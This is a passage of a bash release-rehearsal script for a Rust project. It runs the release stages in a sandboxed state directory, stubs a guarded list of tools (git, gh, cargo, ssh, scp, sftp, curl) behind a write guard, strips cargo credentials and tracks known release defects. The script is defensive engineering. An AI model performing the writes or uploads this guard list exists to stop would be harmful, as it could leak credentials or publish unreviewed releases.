#!/usr/bin/env bash
# rehearse.sh — the nightly release rehearsal (APR-071 spec row B1, H10; E1 #3998).
#
# B1 (rule a, C332): every night on main's head, the same script and the same policy file as release
# day run everything except the tag push and the uploads. Green means exit 0, every lane measured on
# that night's commit, no rerun. The 3 nights before release day are green; a red night resets the
# count (nightly_greens.sh counts this job's scheduled and dispatched runs on main).
#
# H10: a rehearsal makes no write outside its own state directory. Enforced, not promised:
#   * every stage runs with the write guard (lib_write_guard.sh) first on PATH. A write is refused
#     (exit 97) and recorded; one WRITE row makes the night red;
#   * git's `origin` is a bare repository INSIDE the state dir, pinned at the night's commit C, so a
#     `git fetch origin main` in any release script sees C all night, and no git remote reaches GitHub;
#   * CARGO_HOME is a state-dir copy of the real one WITHOUT credentials.toml, so `cargo publish`
#     could not authenticate even if a call got past the guard;
#   * TMPDIR and RELEASE_AP (the release scripts' state dir) are inside it.
#   The one shared thing is cargo's download cache (CARGO_HOME/registry and /git are symlinks to the
#   real ones): a crate download lands there as on any build. That is a cache fill, never a release
#   write -- nothing in it is read by GitHub, crates.io or another host.
#
# THE NIGHT. The release script's own stages, in release-day order (STAGES below). A stage whose
# producer stage did not finish green is `unreached`, never run on made-up inputs. Release day stops
# at the first red; the rehearsal keeps going wherever a stage's inputs exist, so one night names
# every red it can reach.
#
# THE D-LEDGER (spec §1, D1..D7; §4 note under B5: "The rehearsal's first night must be red, naming
# every one of D1 to D7 that is still open. A rehearsal that is green while one of them is open is
# not the release path."). Each D-row names the stage(s) its gate line sits in and the line the
# release scripts print when they stop on it. A D-row is CLEAR only when every one of its stages ran
# green on the night (and, for D7, the night's own bump commit shows the fix). An unreached stage
# clears nothing. Every D-row that is not CLEAR is named in the verdict.
# D3 and D6 are retired: #4967 took their checks off release day, and the rehearsal runs what release
# day runs. D3 was the tag step's coverage gate; #4932 fixed its version-only rule, and the
# dogfood step's coverage row still stops the night on a missing receipt. D6 was the milestone
# freeze, which no release-day script runs, so a row demanding it would hold every night red.
#
# USAGE
#   rehearse.sh --run --state DIR [--commit SHA] [--version V] [--source REPO] [--stages a,b] [--in-run RUN]
#       DIR must not exist (or be empty). SHA defaults to the source's HEAD; V to the lowest open
#       milestone above the workspace version. --stages runs a subset (a development aid: the
#       stages it skips are unreached, so such a night is never green). The lanes stage reads the
#       train on SHA; RUN is the workflow run whose lanes job ran the in-repo lanes at SHA.
#   rehearse.sh --pick-c --cache DIR [--repo DIR] [--remote NAME]
#       C on stdout (B1 Q1): the newest first-parent main commit the models crux bundle (its INDEX on
#       nightly-evidence) and an infra clean-room run (release_lanes.sh measured-cpu) both measured.
#       EXIT 0 · 2 not_measured (a read failed, or no commit both measured: the count resets) · 3.
#   rehearse.sh --judge DIR      the verdict of a finished night (the --run prints it too)
#   rehearse.sh --streak --commit REV --as-of YYYY-MM-DD --cache DIR [--repo DIR] [--history FILE] [--release-path]
#   rehearse.sh --streak --build-streak --cache DIR [--history FILE] [--release-path]
#       NIGHTLY-001 (#8010): with --build-streak, counts consecutive build-* tags whose clean-room check passed via
#       nightly_greens.sh --build-streak (BUILD_WORKFLOW and CLEANROOM_CHECK read once from nightly_greens.sh; cold
#       start fails closed). Without --build-streak, counts nightly.yml's rehearsal nights on REV's ids.
#       the STREAK_NEED counting nights a pass on REV needs (C345 #4, Q9; one since C355 item 6). Each night records the tree id of
#       scripts/release and the blob ids of the stop list and the policy file; a night counts only when
#       its ids equal REV's (release day's), so any change to them resets the count. A night is keyed on
#       the C its own record names (the release-rehearsal artifact), never on the run's head_sha. The count is
#       nightly_greens.sh's over this workflow's scheduled and dispatched runs on main: a dispatched run on main is a
#       night ("\"tonight\" is a concept we control", operator, relayed verbatim 2026-10-11).
#       A run of another lane (its job list shows the rehearsal's pick skipped) is no night, and a day that had only
#       such runs is not_measured: the rehearsal was missed (#8388).
#       Ready prints one RECEIPT line per counting night. EXIT 0 ready · 1 not ready · 2 · 3 as below.
#   rehearse.sh --classify TOOL CWD [ARG...]   READ or WRITE <why>, as the guard decides it
#   rehearse.sh --selftest       the case table: guard must-refuse/must-pass, the stub end to end,
#                                the judge on fixture nights (both polarities), and the rehearsal
#                                workflow's wiring against the train that reads its run (wiring())
#   rehearse.sh --mutants        each planted mutant must turn --selftest RED; REHEARSE_MUTANT_JOBS at once (4)
#
# EXIT  0 GREEN · 1 RED · 2 not_measured (no night to judge, or the box cannot run one) · 3 caller error
set -uo pipefail

SCRIPT_PATH=$(realpath -- "${BASH_SOURCE[0]}") || exit 2
SCRIPT_DIR=$(dirname -- "$SCRIPT_PATH")
REPO=paiml/aprender
GUARDED="git gh cargo ssh scp sftp curl"
# Forbidden AI-tool promotion / Claude trailers on ML/AI release bump commits (D7).
FORBIDDEN_BUMP_TRAILER_RE='^(Co-Authored-By:[[:space:]]*.*(Claude|Anthropic|noreply@anthropic\.com|Copilot|Gemini)|(🤖[[:space:]]*)?Generated (with|by)[[:space:]]+\[?(Claude|Anthropic|Copilot|Gemini|AI([^a-zA-Z0-9]|$)))'
# Allowed Author-Cop trailer grammar for release bump commits (D7).
AUTHOR_COP_RE='^Author-Cop: [a-z0-9]+(-[a-z0-9]+)*-cop(-agy)?$'
# The paragraph a person writes into the CHANGELOG between `prepare_bump.sh V` and `--ship`.
MARK='<!-- one-paragraph summary of the train: EDIT BEFORE --ship -->'
SUMMARY='Release rehearsal (B1): no train summary. This bump is never pushed.'
# C345 #4: "Each night's receipt records the git tree id of scripts/release plus the blob ids of the stop list and
# the policy file. Three counting nights carry identical ids, equal to release day's. Any change resets the count."
IDS_TREE=scripts/release
IDS_STOP=contracts/release-ready-v1.yaml
IDS_POLICY=contracts/model-capability-ladder-v1.yaml
# The workflow whose scheduled and dispatched runs on main hold the counting nights, the floor its REST reads keep, and the
# name of its job (rehearsal-pick's) that only the rehearsal's lane runs: the workflow's other lanes' runs skip it.
WORKFLOW=nightly.yml
LANE_JOB=pick
RATE_FLOOR=1000
# That workflow's file, and the train that reads its run (--in-run): wiring() holds the one to the other.
REHEARSAL_WF="$SCRIPT_DIR/../../.github/workflows/$WORKFLOW"
TRAIN_SCRIPT="$SCRIPT_DIR/nightly_train.sh"
# A night's own record: the artifact its rehearse job uploads (night.txt, rehearsal/night.env, ...). The streak reads
# it for the night's C, newest night first, and reads none past the night that makes nightly_greens.sh's NEED.
RECORD_ARTIFACT=release-rehearsal
# C355 item 6 (operator, 2026-10-10): the 3-night check goes to one night; the count is lowered, the check stays.
STREAK_NEED=1
# B1 Q1: C is the newest first-parent main commit that both the models crux bundle and an infra clean-room run
# measured. The bundle and its INDEX sit on EVIDENCE_BRANCH under MODELS_DIR; the walk reads main's newest PICK_DEPTH
# first-parent commits, and a commit further back is no night's C. The bound is in commits, sized from main's merge rate:
# 60 was about five days of main in early October 2026, and on 2026-10-11 main merged 34 first-parent commits in 24 hours
# (64 in 72), so 60 was under two days. A crux bundle written at night is first read by the next morning's rehearsal, and
# its C was measured by the clean-room a day or more before, so the walk fell short (#5062). 200 is about six days at that rate.
EVIDENCE_BRANCH=nightly-evidence
MODELS_DIR=models-crux
PICK_DEPTH=200

# shellcheck source=scripts/release/lib_write_guard.sh
. "$SCRIPT_DIR/lib_write_guard.sh" || exit 2

# STAGES: name | needs (a stage that must have finished green, or -) | command, run from the clone root.
# $V is the train's version. ap:<step> is autopilot.sh run for that one step: its setup is re-entrant.
# stage_summary and stage_cascade are functions below, run in the stage's own shell.
stages_table() {
    cat <<'STAGES'
lanes|-|env -u INBOX bash scripts/release/nightly_train.sh --out "$RELEASE_REHEARSAL_TRAIN" --commit "$RELEASE_REHEARSAL_C" ${RELEASE_REHEARSAL_IN_RUN:+--in-run "$RELEASE_REHEARSAL_IN_RUN"}
t2|-|stage_t2
bump|-|stage_bump
summary|bump|stage_summary
ship|summary|stage_ship
ap:dogfood|ship|bash scripts/release/autopilot.sh "$V" rehearsal dogfood dogfood
ap:models|ship|bash scripts/release/autopilot.sh "$V" rehearsal models models
ap:readiness|ap:models|bash scripts/release/autopilot.sh "$V" rehearsal readiness readiness
ap:tag|ship|bash scripts/release/autopilot.sh "$V" rehearsal tag tag
ap:cleanroom|ap:tag|bash scripts/release/autopilot.sh "$V" rehearsal cleanroom cleanroom
ap:assets|ap:tag|bash scripts/release/autopilot.sh "$V" rehearsal assets assets
ap:preflight|ap:tag|bash scripts/release/autopilot.sh "$V" rehearsal preflight preflight
ap:publish|ap:tag|bash scripts/release/autopilot.sh "$V" rehearsal publish publish
ap:dryrun|ap:tag|bash scripts/release/autopilot.sh "$V" rehearsal dryrun dryrun
cascade|ap:preflight|stage_cascade
STAGES
}

# DLEDGER: row | stages its gate line sits in (comma list) | the line the scripts print when they stop
# on it (ERE) | the defect, as the spec states it. D7 also has a trace check (dledger_d7).
dledger_table() {
    cat <<'DLEDGER'
D1|ap:preflight,cascade|FAIL +R4 HEAD .* is not an ancestor of origin/release/|preflight R4 requires origin/release/<V>, which no script creates
D2|t2,ap:dogfood|\[FAIL\] declared:check_model_ladder|the dogfood ladder gate runs with no CRUX receipt dir, beside the models lane that writes them
D4|cascade|FAIL +R7 |the cascade's own preflight runs without the CRUX receipts
D5|ship|no T-2 GO receipt for |prepare_bump.sh --ship needs a T-2 GO that cannot exist
D7|ship|-|the bump commit's trailer names a model the fleet does not use
DLEDGER
}

die3() { printf 'rehearse.sh: caller error: %s\n' "$*" >&2; exit 3; }

# ------------------------------------------------------------------ the night --
# install_guard STATE [C [RUN]] -> stubs + a credential-free CARGO_HOME under STATE; prints the env file path.
# C is the night's commit: the release scripts' rehearsal seams (lib_rehearsal.sh) read the night's train
# bundle in STATE/train for it. RUN is the workflow run whose lanes job ran the in-repo lanes at C.
install_guard() {
    local st=$1 c=${2:-} run=${3:-} ch bin real t f
    ch="$st/cargo-home"; bin="$ch/bin"
    mkdir -p "$bin" "$st/tmp" "$st/ap" "$st/logs" "$st/train" || return 2
    : > "$st/calls.tsv" || return 2
    local src_home=${CARGO_HOME:-$HOME/.cargo}
    for f in registry git config.toml config; do
        [ -e "$src_home/$f" ] && ln -sfn "$src_home/$f" "$ch/$f"
    done
    if [ -d "$src_home/bin" ]; then
        for f in "$src_home"/bin/*; do
            [ -e "$f" ] || continue
            ln -sfn "$f" "$bin/${f##*/}"
        done
    fi
    {
        printf 'export WG_STATE=%q WG_CALLS=%q\n' "$st" "$st/calls.tsv"
        for t in $GUARDED; do
            real=$(PATH="$src_home/bin:$PATH" type -P "$t") || real=""
            printf 'export WG_REAL_%s=%q\n' "$(printf '%s' "$t" | tr '[:lower:]' '[:upper:]')" "$real"
            rm -f "${bin:?}/${t:?}"
            printf '#!/usr/bin/env bash\n# rehearsal write guard stub for %s (rehearse.sh install_guard)\n. %q || exit 98\nwg_stub %s "$@"\n' \
                "$t" "$SCRIPT_DIR/lib_write_guard.sh" "$t" > "$bin/$t" && chmod +x "$bin/$t" || return 2
        done
        printf 'export CARGO_HOME=%q TMPDIR=%q RELEASE_AP=%q RELEASE_REHEARSAL=1\n' "$ch" "$st/tmp" "$st/ap"
        printf 'export RELEASE_REHEARSAL_C=%q RELEASE_REHEARSAL_TRAIN=%q RELEASE_REHEARSAL_IN_RUN=%q\n' "$c" "$st/train" "$run"
        printf 'export PATH=%q:"$PATH"\n' "$bin"
        printf 'unset CARGO_REGISTRY_TOKEN\n'
    } > "$st/guard.env" || return 2
    printf '%s\n' "$st/guard.env"
}

# main_already_bumped REPO V -> rc 0 when REPO's workspace Cargo.toml is already at V
main_already_bumped() {
    local cur
    cur=$(sed -n '/^\[workspace.package\]/,/^\[/s/^version *= *"\([^"]*\)".*/\1/p' "$1/Cargo.toml" 2>/dev/null | head -1)
    [ -n "$cur" ] && [ "$cur" = "$2" ]
}

# require_crux_cert_if_covered V -> fail-closed CRUX cert check when standing policy covers V
require_crux_cert_if_covered() {
    local v=$1 fn pol
    fn=$(ap_policy_fn scripts/release/autopilot.sh)
    [ -n "$fn" ] || { echo "STOP autopilot.sh has no ap_policy_applies"; return 1; }
    pol=$( . <(printf '%s\n' "$fn") && ap_policy_applies "$v" ) || { echo "STOP policy unreadable for $v"; return 1; }
    case $pol in 1) [ -f "evidence/crux/$v/prompt-certification.json" ] || { echo "STOP missing evidence/crux/$v/prompt-certification.json"; return 1; } ;; 0) ;; *) echo "STOP bad policy '$pol'"; return 1 ;; esac
}

# stage_bump: prepare_bump.sh on unbumped main; on already-bumped main, prove version/cert/CHANGELOG and cut bump wt
stage_bump() {
    if ! main_already_bumped "$PWD" "$V"; then bash scripts/release/prepare_bump.sh "$V"; return $?; fi
    local c b="$RELEASE_AP/bump" sec_n v_re="${V//./\\.}"
    c=$(cat -- "$RELEASE_AP/preflight.commit" 2>/dev/null) || { echo "STOP no $RELEASE_AP/preflight.commit"; return 1; }
    [ "$c" = "${RELEASE_REHEARSAL_C:-}" ] && [ -f "$RELEASE_AP/preflight-$c.verdict" ] || { echo "STOP T-2 did not judge $RELEASE_REHEARSAL_C"; return 1; }
    bash scripts/bump-version.sh --check || { echo "STOP bump-version.sh --check failed on $V"; return 1; }
    require_crux_cert_if_covered "$V" || return 1
    sec_n=$(grep -cE "^## \[$v_re\]( |$)" CHANGELOG.md 2>/dev/null || true)
    [ "$sec_n" = 1 ] || { echo "STOP CHANGELOG.md has $sec_n section(s) for [$V], expected 1"; return 1; }
    grep -qF "$MARK" CHANGELOG.md && { echo "STOP CHANGELOG [$V] still carries placeholder"; return 1; }
    [ ! -e "$b" ] || { echo "STOP $b already exists"; return 1; }
    git worktree add -q -b "release-$V" "$b" "$c" || { echo "STOP worktree add failed for $c"; return 1; }
    echo "BUMPED ALREADY: Cargo.toml and CHANGELOG [$V] proved on $c (no duplicate bump)"
}

# stage_summary: the CHANGELOG paragraph a person writes between the bump and --ship, as a fixed one
stage_summary() {
    local f="$RELEASE_AP/bump/CHANGELOG.md" s
    [ -f "$f" ] || { echo "no $f: the bump stage left no tree"; return 1; }
    s=$(cat -- "$f"; printf x) || return 1
    s=${s%x}
    if main_already_bumped "$PWD" "$V" && [[ $s != *"$MARK"* ]]; then
        awk -v h="## [$V]" 'index($0, h) == 1 {f = 1; next} f && /^## \[/ {exit} f' "$f" > "$RELEASE_AP/release_notes.md"
        [ -s "$RELEASE_AP/release_notes.md" ] || { echo "the CHANGELOG [$V] section is empty"; return 1; }
        echo "summary: main already bumped to $V -- proved CHANGELOG [$V] summary (placeholder-free)"
        return 0
    fi
    [[ $s == *"$MARK"* ]] || { echo "the CHANGELOG has no placeholder to replace"; return 1; }
    printf '%s' "${s/"$MARK"/"$SUMMARY"}" > "$f" || return 1
    echo "summary: placeholder replaced with the rehearsal's fixed paragraph"
}

# stage_ship: prepare_bump.sh --ship on unbumped main; on already-bumped main, enforce T-2 GO + version + CHANGELOG
stage_ship() {
    if ! main_already_bumped "$PWD" "$V"; then bash scripts/release/prepare_bump.sh "$V" --ship; return $?; fi
    local c="${RELEASE_REHEARSAL_C:-}" rcpt
    cd -- "$RELEASE_AP/bump" || { echo "STOP no $RELEASE_AP/bump"; return 1; }
    rcpt="$RELEASE_AP/preflight-$c.verdict"
    [ -f "$rcpt" ] && grep -qE "^GO $c( |\$)" "$rcpt" || { echo "STOP no T-2 GO receipt for $c ($rcpt)"; return 1; }
    grep -qF "$MARK" CHANGELOG.md && { echo "STOP CHANGELOG [$V] still carries placeholder"; return 1; }
    bash scripts/bump-version.sh --check > /dev/null 2>&1 || { echo "STOP bump-version.sh --check failed"; return 1; }
    [ -s "$RELEASE_AP/release_notes.md" ] || { echo "STOP release_notes.md is empty for $V"; return 1; }
    require_crux_cert_if_covered "$V" || return 1
    printf 'REHEARSED ALREADY-BUMPED %s (Cargo.toml and CHANGELOG [%s] proved; nothing pushed, opened or armed)\n' "$c" "$V"
}

# ap_policy_fn AUTOPILOT -> the text of its ap_policy_applies function, empty when it has none
ap_policy_fn() { awk '/^ap_policy_applies\(\) \{/,/^\}/' "$1" 2>/dev/null; }

# stage_t2: t2_preflight.sh on C, handed the CRUX receipts the night's models job relayed for C (D2). The
# models job uploads its verified bundle and the workflow hands its directory down as
# RELEASE_REHEARSAL_CRUX_DIR; the certification is C's own, as models_t1.sh reads it. Without a directory the
# call is bare, as a local run has none. A directory that is not one, or a C with no certification, stops.
stage_t2() {
    local d=${RELEASE_REHEARSAL_CRUX_DIR:-} ver
    if [ -n "$d" ]; then
        [ -d "$d" ] || { echo "STOP rehearsal: RELEASE_REHEARSAL_CRUX_DIR $d is not a directory"; return 1; }
        ver=$(sed -n '/^\[workspace.package\]/,/^\[/s/^version *= *"\([^"]*\)".*/\1/p' Cargo.toml | head -1)
        [ -f "evidence/crux/$ver/prompt-certification.json" ] \
            || { echo "STOP rehearsal: C has no evidence/crux/${ver:-?}/prompt-certification.json"; return 1; }
        export MODEL_LADDER_CRUX_DIR="$d" CRUX_CERT="$PWD/evidence/crux/$ver/prompt-certification.json"
    fi
    bash scripts/release/t2_preflight.sh "$V" --commit "$RELEASE_REHEARSAL_C"
}

# stage_cascade: cascade-publish.sh --rehearse, run as release day's cascade step runs the drain
# (autopilot.sh step 6). It runs from the release worktree at the bump commit, where the preflight
# step ran; from the clone it judged C, not the commit the tag step names. Under the standing
# release policy it is handed the CRUX receipts the models step measured and the bump's
# certification. Without them R7 refuses (D4). Release day's own ap_policy_applies judges the
# policy, read from the release commit's autopilot.sh.
stage_cascade() {
    local w="$RELEASE_AP/wt" h fn pol
    h=$(git -C "$w" rev-parse -q --verify HEAD 2>/dev/null) || h=""
    if [ -z "$h" ] || [ "$h" != "${RELEASE_REHEARSAL_MC:-}" ]; then
        echo "STOP rehearsal: the release worktree $w is at ${h:-no commit}, not the bump commit ${RELEASE_REHEARSAL_MC:-(unset)}"
        return 1
    fi
    cd -- "$w" || return 1
    fn=$(ap_policy_fn scripts/release/autopilot.sh)
    [ -n "$fn" ] || { echo "STOP rehearsal: the release commit's autopilot.sh has no ap_policy_applies"; return 1; }
    pol=$( . <(printf '%s\n' "$fn") && ap_policy_applies "$V" ) \
        || { echo "STOP rehearsal: the standing release policy cannot be judged for $V"; return 1; }
    case $pol in
        1) MODEL_LADDER_CRUX_DIR="$RELEASE_AP/models-t1" CRUX_CERT="$w/evidence/crux/$V/prompt-certification.json" \
               bash scripts/cascade-publish.sh --rehearse ;;
        0) bash scripts/cascade-publish.sh --rehearse ;;
        *) echo "STOP rehearsal: ap_policy_applies printed '$pol' for $V, not 1 or 0"; return 1 ;;
    esac
}

# crates_io_newest -> highest non-yanked aprender version on crates.io (fail closed on read/parse error)
crates_io_newest() {
    local v
    if [ -n "${REHEARSE_CRATES_NEWEST:-}" ]; then
        [[ $REHEARSE_CRATES_NEWEST =~ ^[0-9]+\.[0-9]+\.[0-9]+$ ]] && { printf '%s\n' "$REHEARSE_CRATES_NEWEST"; return 0; }
        return 1
    fi
    v=$(curl -fsSL --max-time 15 https://index.crates.io/ap/re/aprender 2>/dev/null \
        | jq -rs '[.[] | select(.yanked != true) | .vers] | .[]' 2>/dev/null \
        | grep -E '^[0-9]+\.[0-9]+\.[0-9]+$' | sort -V | tail -n 1) || return 1
    [ -n "$v" ] && printf '%s\n' "$v"
}

# default_version SOURCE -> workspace version when untagged and strictly above crates.io newest,
# else the lowest V above the workspace version with an open "EPIC: release train V" issue.
default_version() {
    local cur newest
    cur=$(sed -n '/^\[workspace\.package\]/,/^\[/s/^version *= *"\([^"]*\)".*/\1/p' "$1/Cargo.toml" | head -1)
    [[ $cur =~ ^[0-9]+\.[0-9]+\.[0-9]+$ ]] || return 1
    if ! git -C "$1" rev-parse -q --verify "refs/tags/v$cur" >/dev/null 2>&1; then
        newest=$(crates_io_newest) || { echo "STOP default_version: v$cur is untagged and crates.io index is unreadable" >&2; return 1; }
        if [ "$cur" != "$newest" ] && [ "$(printf '%s\n%s\n' "$newest" "$cur" | sort -V | tail -n 1)" = "$cur" ]; then
            printf '%s\n' "$cur"; return 0
        fi
    fi
    gh issue list --repo "$REPO" --label epic --state open --limit 200 --json title --jq '.[].title' 2>/dev/null \
        | sed -nE 's/^EPIC: release train ([0-9]+\.[0-9]+\.[0-9]+)( .*)?$/\1/p' | { cat; printf '%s\n' "$cur"; } \
        | sort -uV | awk -v c="$cur" 'f { print; exit } $0 == c { f = 1 }' | grep .
}

run_night() {
    local st="" commit="" v="" src="" only="" inrun="" env name needs cmd rc start
    while [ $# -gt 0 ]; do
        case $1 in
            --state) st=${2:-}; shift 2 ;;
            --commit) commit=${2:-}; shift 2 ;;
            --version) v=${2:-}; shift 2 ;;
            --source) src=${2:-}; shift 2 ;;
            --stages) only=${2:-}; shift 2 ;;
            --in-run) inrun=${2:-}; shift 2 ;;
            *) die3 "unknown option $1" ;;
        esac
    done
    [ -z "$inrun" ] || [[ $inrun =~ ^[1-9][0-9]*$ ]] || die3 "--in-run must be a run id, not '$inrun'"
    [ -n "$st" ] || die3 "--state DIR is required"
    [ ! -e "$st" ] || [ -z "$(ls -A -- "$st" 2>/dev/null)" ] || die3 "--state $st exists and is not empty"
    mkdir -p "$st" || exit 2
    st=$(realpath -- "$st") || exit 2
    src=${src:-$(cd "$SCRIPT_DIR/../.." && pwd)}
    commit=$(git -C "$src" rev-parse --verify "${commit:-HEAD}^{commit}") || die3 "no commit ${commit:-HEAD} in $src"
    [ -n "$v" ] || v=$(default_version "$src") || true
    [[ $v =~ ^[0-9]+\.[0-9]+\.[0-9]+$ ]] || { echo "not_measured: no train version (pass --version)"; exit 2; }
    # origin: a bare repo inside the state dir, main pinned at C. The clone fetches from it. Both borrow
    # the source's objects read-only (--shared: alternates, no copy); every new object lands in the state dir.
    local srcgit
    srcgit=$(git -C "$src" rev-parse --path-format=absolute --git-common-dir) || exit 2
    git clone -q --bare --shared -- "$srcgit" "$st/origin.git" || exit 2
    git -C "$st/origin.git" update-ref refs/heads/main "$commit" || exit 2
    git clone -q --shared -- "$st/origin.git" "$st/clone" || exit 2
    git -C "$st/clone" checkout -q --detach "$commit" || exit 2
    git -C "$st/clone" config user.name "release rehearsal" && git -C "$st/clone" config user.email "rehearsal@invalid" || exit 2
    env=$(install_guard "$st" "$commit" "$inrun") || exit 2
    night_env "$st" "$commit" "$v" "$src" || exit 2
    printf 'stage\trc\tcommit\tseconds\n' > "$st/stages.tsv"
    while IFS='|' read -r name needs cmd; do
        [ -n "$name" ] || continue
        if [ -n "$only" ] && [[ ",$only," != *",$name,"* ]]; then continue; fi
        if [ "$needs" != - ] && ! awk -F'\t' -v n="$needs" '$1 == n && $2 == 0 { f = 1 } END { exit !f }' "$st/stages.tsv"; then
            printf '%s\tunreached\t-\t0\n' "$name" >> "$st/stages.tsv"; continue
        fi
        start="$SECONDS"
        run_stage "$st" "$env" "$name" "$cmd" "$v"; rc=$?
        if [ "$name" = ship ] && [ "$rc" = 0 ] && ! handoff_bump "$st" "$env" "$commit" "$v"; then
            printf 'STOP rehearsal: the ship stage made no bump commit on %s that the release steps can read\n' "$commit" >> "$st/logs/ship.log"
            rc=1
        fi
        printf '%s\t%s\t%s\t%s\n' "$name" "$rc" "$(stage_commit "$st" "$name" "$commit")" "$(( SECONDS - start ))" >> "$st/stages.tsv"
    done < <(stages_table)
    record_bump "$st" "$commit" "$v"
    judge "$st"
}

# ap_gate_files DIR -> one "name<TAB>mtime<TAB>sha256" line per gate file directly in DIR, C-sorted
# (STATUS and autopilot.log are carried by byte offset instead). run_stage diffs two of these: a file
# that is new, or whose content or mtime changed, is the stage's own. Content, not an mtime stamp: mtime
# ticks are coarse (one jiffy), so a file a fast stage writes in the stamp's own tick reads as not newer.
ap_gate_files() {
    local f t
    find "$1" -maxdepth 1 -type f ! -name STATUS ! -name autopilot.log -printf '%f\t%T@\n' |
        while IFS=$'\t' read -r f t; do
            printf '%s\t%s\t%s\n' "$f" "$t" "$(sha256sum < "$1/$f")"
        done | LC_ALL=C sort
}

# run_stage STATE ENV NAME CMD V -> the stage's exit status. Its log is its own output, then what it
# added to the release scripts' state: each gate's output file there (preflight.log, publish-dryrun.log,
# ...), then what autopilot.sh `say`s into RELEASE_AP's autopilot.log and STATUS, not stdout -- STATUS
# last, so the stage's own STOP line is the last stop line in the log (stage_tail).
# The verdict and the D-ledger read the log, so a stop autopilot.sh printed only there still counts.
run_stage() {
    local st=$1 env=$2 name=$3 cmd=$4 v=$5 log rc f s0 l0 before
    log="$st/logs/${name//:/_}.log"
    s0=$(stat -c %s -- "$st/ap/STATUS" 2>/dev/null) || s0=0
    l0=$(stat -c %s -- "$st/ap/autopilot.log" 2>/dev/null) || l0=0
    before=$(ap_gate_files "$st/ap" 2>/dev/null)
    if [ -n "${REHEARSE_GH_TOKEN_CMD:-}" ]; then
        local _tok="" _x=""
        case $- in *x*) _x=1; set +x ;; esac
        if ! _tok=$(bash -c -- "$REHEARSE_GH_TOKEN_CMD" 2>/dev/null) || [ -z "$_tok" ] || [[ $_tok == *$'\n'* ]]; then
            [ -z "$_x" ] || set -x; printf 'STOP rehearsal: REHEARSE_GH_TOKEN_CMD failed\n' > "$log"; return 1
        fi
        export GH_TOKEN="$_tok" INFRA_TOKEN="$_tok"; unset _tok; [ -z "$_x" ] || set -x
    fi
    ( cd "$st/clone" || exit 2
      # shellcheck disable=SC1090
      . "$env" || exit 2
      export WG_STAGE=$name V=$v
      case $cmd in stage_summary|stage_cascade|stage_t2) "$cmd" ;; stage_bump|stage_ship) "$cmd" ;; *) bash -c -- "$cmd" ;; esac ) > "$log" 2>&1 < /dev/null
    rc=$?
    {
        while IFS= read -r f; do
            printf '== RELEASE_AP/%s ==\n' "$f"; cat -- "$st/ap/$f"
        done < <(ap_gate_files "$st/ap" | LC_ALL=C comm -13 <(printf '%s\n' "$before") - | cut -f1)
        [ -f "$st/ap/autopilot.log" ] && { printf '== RELEASE_AP/autopilot.log (this stage) ==\n'; tail -c +"$((l0 + 1))" -- "$st/ap/autopilot.log"; }
        [ -f "$st/ap/STATUS" ] && { printf '== RELEASE_AP/STATUS (this stage) ==\n'; tail -c +"$((s0 + 1))" -- "$st/ap/STATUS"; }
    } >> "$log" 2>/dev/null
    return "$rc"
}

# handoff_bump STATE ENV C -> rc 0 when the ship stage's local bump commit is one commit on C and is now
# the release commit: the in-state origin's main moves to it, as the merged bump PR moves main on
# release day (B1 quorum Q2 (a)), and autopilot.sh reads it as RELEASE_REHEARSAL_MC. Every write here
# is inside the state dir.
handoff_bump() {
    local st=$1 env=$2 c=$3 v=${4:-} h
    h=$(git -C "$st/ap/bump" rev-parse --verify -q HEAD) || return 1
    if [ "$h" = "$c" ] && [ -n "$v" ] && main_already_bumped "$st/clone" "$v" && git -C "$st/ap/bump" diff --quiet HEAD; then
        printf 'export RELEASE_REHEARSAL_MC=%q\n' "$h" >> "$env"
        return 0
    fi
    [ "$(git -C "$st/ap/bump" rev-parse --verify -q "$h^")" = "$c" ] || return 1
    git -C "$st/clone" update-ref refs/rehearsal/bump "$h" || return 1
    git -C "$st/origin.git" fetch -q "$st/clone" "+refs/rehearsal/bump:refs/heads/main" || return 1
    printf 'export RELEASE_REHEARSAL_MC=%q\n' "$h" >> "$env"
}

# stage_commit STATE STAGE C -> the commit the stage measured: C before the bump, the bump commit after
stage_commit() {
    case $2 in
        lanes|t2|bump|summary|ship) printf '%s' "$3" ;;
        *) git -C "$1/ap/bump" rev-parse HEAD 2>/dev/null || printf '%s' - ;;
    esac
}

# record_bump STATE C -> bump.msg (the bump commit's message) and bump.parent, when the ship stage made one
record_bump() {
    local b="$1/ap/bump" v=${3:-} h
    h=$(git -C "$b" rev-parse HEAD 2>/dev/null) || return 0
    if [ "$h" = "$2" ]; then
        [ -n "$v" ] && main_already_bumped "$1/clone" "$v" && git -C "$b" diff --quiet HEAD || return 0
        git -C "$b" log -1 --format=%B "$h" > "$1/bump.msg" 2>/dev/null
        printf '%s\n' "$h" > "$1/bump.commit"
        : > "$1/bump.already"
        return 0
    fi
    git -C "$b" log -1 --format=%B "$h" > "$1/bump.msg" 2>/dev/null
    git -C "$b" rev-parse "$h^" > "$1/bump.parent" 2>/dev/null
    printf '%s\n' "$h" > "$1/bump.commit"
}

# ------------------------------------------------------------------ the ids --
# release_ids REPO REV -> "tree=<id> stop=<id> policy=<id>" for REV in REPO's git (C345 #4). rc 1: REV lacks one
# of the three, the reason on stderr, so its ids equal no tree that has them; rc 2: REPO has no commit REV.
release_ids() {
    local g=$1 r=$2 c k name p want id out=""
    c=$(git -C "$g" rev-parse -q --verify "$r^{commit}") || { echo "no commit $r in $g" >&2; return 2; }
    for k in "tree:$IDS_TREE:tree" "stop:$IDS_STOP:blob" "policy:$IDS_POLICY:blob"; do
        IFS=: read -r name p want <<< "$k"
        id=$(git -C "$g" rev-parse -q --verify "$c:$p") && [ "$(git -C "$g" cat-file -t "$id")" = "$want" ] \
            || { echo "$c has no $want $p" >&2; return 1; }
        out="$out${out:+ }$name=$id"
    done
    printf '%s\n' "$out"
}

# night_env ST C V REPO -> ST/night.env: the night's commit, version, source and start, then C's ids:
# IDS=<ids>, or IDS=- and IDS_WHY=<reason> (the judge turns that red)
night_env() {
    local ids
    printf 'C=%s\nV=%s\nSOURCE=%s\nSTARTED=%s\n' "$2" "$3" "$4" "$(date -u -d "@${SOURCE_DATE_EPOCH:-$(date +%s)}" +%FT%TZ)" > "$1/night.env" || return 2
    if ids=$(release_ids "$4" "$2" 2>&1); then printf 'IDS=%s\n' "$ids"
    else printf 'IDS=-\nIDS_WHY=%s\n' "${ids%%$'\n'*}"; fi >> "$1/night.env"
    # AGE: how far C is down main's first parents when the night starts (#5062: pick may reach 200 merges back, so a
    # green says which C it judged and how old that C is). Read from the checkout's origin/main; none there is AGE=-.
    local mh k
    if mh=$(git -C "$4" rev-parse -q --verify refs/remotes/origin/main^{commit} 2>/dev/null) \
